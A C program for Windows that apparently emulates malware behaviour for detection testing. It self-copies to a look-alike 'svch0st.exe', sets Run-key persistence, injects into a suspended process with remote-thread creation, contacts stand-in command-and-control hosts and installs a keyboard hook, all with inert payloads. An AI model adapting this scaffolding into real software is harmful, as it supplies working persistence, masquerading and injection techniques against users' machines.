#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <stdio.h>
int main(int c,char**v){ char me[260],b[64]; DWORD n; HKEY k; WSADATA w; HANDLE h; 
 if(c>1){ Sleep(1500); return 0; }
 GetModuleFileNameA(0,me,260); CopyFileA(me,"C:\\users\\Public\\svch0st.exe",0);
 h=CreateFileW(L"C:\\users\\Public\\note \"x\".txt",GENERIC_WRITE,0,0,CREATE_ALWAYS,0,0); if(h==INVALID_HANDLE_VALUE) h=CreateFileW(L"C:\\users\\Public\\note.txt",GENERIC_WRITE,0,0,CREATE_ALWAYS,0,0); WriteFile(h,"hello",5,&n,0); CloseHandle(h);
 RegCreateKeyExA(HKEY_CURRENT_USER,"Software\\TestCo\\App",0,0,0,KEY_ALL_ACCESS,0,&k,0); RegSetValueExA(k,"id",0,REG_SZ,(BYTE*)"7",2); RegCloseKey(k);
 RegOpenKeyExW(HKEY_CURRENT_USER,L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",0,KEY_SET_VALUE,&k); RegSetValueExW(k,L"Upd",0,REG_SZ,(BYTE*)L"C:\\users\\Public\\svch0st.exe",56); RegCloseKey(k);
 STARTUPINFOA s={sizeof s}; PROCESS_INFORMATION p; char cl[]="cmd.exe /c echo hi > C:\\users\\Public\\e.txt"; CreateProcessA(0,cl,0,0,0,0,0,0,&s,&p);
 STARTUPINFOA s2={sizeof s2}; char c2[300]; sprintf(c2,"\"%s\" child",me); CreateProcessA(0,c2,0,0,0,CREATE_SUSPENDED,0,0,&s2,&p);
 void*r=VirtualAllocEx(p.hProcess,0,4096,MEM_COMMIT|MEM_RESERVE,PAGE_EXECUTE_READWRITE); SIZE_T z; WriteProcessMemory(p.hProcess,r,"\xc3",1,&z); CreateRemoteThread(p.hProcess,0,0,(LPTHREAD_START_ROUTINE)r,0,0,0); ResumeThread(p.hThread);
 WSAStartup(0x202,&w); struct addrinfo*a=0; getaddrinfo("c2.test.example","443",0,&a); SOCKET q=socket(AF_INET,SOCK_STREAM,0); struct sockaddr_in t={0}; t.sin_family=AF_INET; t.sin_port=htons(4444); t.sin_addr.s_addr=inet_addr("203.0.113.77"); connect(q,(void*)&t,sizeof t);
 q=socket(AF_INET,SOCK_STREAM,0); if(a){ connect(q,a->ai_addr,a->ai_addrlen); send(q,"HELLO",5,0);} 
 FARPROC f=GetProcAddress(LoadLibraryA("user32.dll"),"SetWindowsHookExA"); if(f)((HHOOK(WINAPI*)(int,HOOKPROC,HINSTANCE,DWORD))f)(13,(HOOKPROC)GetProcAddress(LoadLibraryA("user32.dll"),"DefWindowProcA"),GetModuleHandleA(0),0);
 unsigned char*x=VirtualAlloc(0,4096,MEM_COMMIT,PAGE_EXECUTE_READWRITE); Sleep(2000); DeleteFileA("C:\\users\\Public\\note.txt"); return 5; }
